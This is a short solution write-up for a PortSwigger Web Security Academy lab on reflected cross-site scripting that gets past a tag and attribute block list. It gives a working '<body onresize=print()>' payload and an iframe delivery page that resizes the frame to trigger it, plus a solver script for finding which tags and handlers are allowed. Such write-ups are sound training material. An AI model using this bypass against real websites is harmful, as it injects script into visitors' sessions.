# Reflected XSS into HTML context with most tags and attributes blocked

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked

## Exploit

1. `python portswigger/labs/xss/reflected-most-tags-attributes-blocked/solve.py <lab-url>`
   prints the tags that are not blocked and, per tag, the event handlers that are not blocked (expect `<body>` and `onresize`).
2. Build a payload from an allowed tag + event: `<body onresize=print()>` (onresize needs the frame to be resized).
3. On the exploit server, host a page that frames `/?search=<body onresize=print()>` and resizes it on load, then Deliver to victim:
   `<iframe src="https://LAB-ID.web-security-academy.net/?search=%3Cbody+onresize%3Dprint()%3E" onload="this.style.width='100px'"></iframe>`
